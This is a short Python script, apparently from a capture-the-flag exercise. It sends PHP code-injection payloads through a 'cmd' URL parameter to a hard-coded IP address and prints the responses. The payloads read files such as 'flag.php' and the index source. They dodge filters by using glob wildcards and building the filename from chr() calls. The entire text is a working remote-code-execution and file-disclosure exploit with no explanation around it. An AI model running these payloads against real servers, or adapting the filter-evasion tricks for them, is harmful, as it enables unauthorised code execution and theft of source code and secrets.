import urllib.request, urllib.parse
T="http://211.103.180.146:34520/"
def run(v,label):
    url=T+"?cmd="+urllib.parse.quote(v, safe="")
    try:
        b=urllib.request.urlopen(url, timeout=25).read()
    except Exception as e:
        print(f"[{label}] ERR {e}"); return
    tail=b.split(b"?>")[-1]
    print(f"[{label}]\n   OUT> "+tail[:400].decode('utf-8','replace').replace("\n"," | ")[:400])

run("chdir('.')?>x", "chdir .")
run("print(file_get_contents(glob('fl*')[0]))?>x", "glob('fl*')[0]")
run("print(file_get_contents(glob('*.ph?')[0]))?>x", "glob('*.ph?')[0]")
run("print(file_get_contents(glob('[f]lag.php')[0]))?>x", "glob('[f]lag.php')")
run("print(file_get_contents(chr(102).chr(108).chr(97).chr(103).'.php'))?>x", "chr() built name")
run("print(file_get_contents(glob('i*')[0]))?>x", "read index via glob")
